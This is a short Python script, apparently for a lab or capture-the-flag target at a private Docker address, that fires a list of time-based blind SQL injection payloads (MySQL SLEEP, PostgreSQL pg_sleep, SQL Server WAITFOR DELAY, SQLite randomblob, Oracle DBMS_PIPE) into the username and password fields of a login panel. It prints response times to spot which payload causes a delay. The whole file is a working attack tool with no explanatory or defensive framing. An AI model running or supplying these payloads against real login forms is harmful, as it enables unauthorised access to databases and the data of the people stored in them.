import requests, time
url="http://172.17.0.2/panel/index.php"
payloads = [
 "' OR SLEEP(3) OR 'a'='b",
 "' OR (SELECT SLEEP(3)) OR 'a'='b",
 "' OR IF(1=1,SLEEP(3),0) OR 'x'='y",
 "' OR CASE WHEN 1=1 THEN SLEEP(3) ELSE 0 END OR 'x'='y",
 "' OR (SELECT 1 FROM pg_sleep(3))=1 OR 'x'='y",
 "' OR (SELECT 1 FROM pg_sleep(3) LIMIT 1) IS NULL OR 'x'='y",
 "' OR length(randomblob(300000000))>0 OR 'x'='y",
 "' OR hex(randomblob(100000000))!='' OR 'x'='y",
 "'; WAITFOR DELAY '00:00:03'--",
 "' OR 1=DBMS_PIPE.RECEIVE_MESSAGE('x',3) OR 'a'='b",
 "1 OR SLEEP(3)",
 "1 OR (SELECT SLEEP(3))",
 "1 OR length(randomblob(300000000))>0",
 "admin' OR SLEEP(3)#",
 "admin' OR SLEEP(3) -- ",
 "' OR SLEEP(3)#",
 "' OR SLEEP(3)-- -",
]
for field in ("username","password"):
    for p in payloads:
        data={"username":"nonexistent","password":"x"}
        data[field]=p
        t=time.time()
        try:
            r=requests.post(url,data=data,timeout=12)
            dt=time.time()-t
            print(f"{field:8s} {dt:5.2f}s code={r.status_code} len={len(r.content)} payload={p}")
        except Exception as e:
            print(f"{field:8s} ERR {time.time()-t:.2f}s {p} {e}")
